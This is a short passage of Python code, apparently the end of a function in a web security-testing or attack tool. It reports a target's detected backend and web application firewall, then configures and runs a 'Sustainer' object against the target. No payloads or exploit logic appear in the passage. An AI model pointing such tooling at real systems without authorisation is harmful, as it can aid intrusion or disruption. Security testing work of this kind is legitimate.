    print(f"  Backend: {backend or 'UNKNOWN'} | WAF: {waf or 'NONE'}")
    print(f"{'='*70}\n")

    config = SustainConfig(
        target=target,
        backend=backend,
        waf=waf,
        json_endpoints=json_eps,
        **kwargs,
    )

    sustainer = Sustainer(config)
    return await sustainer.run()
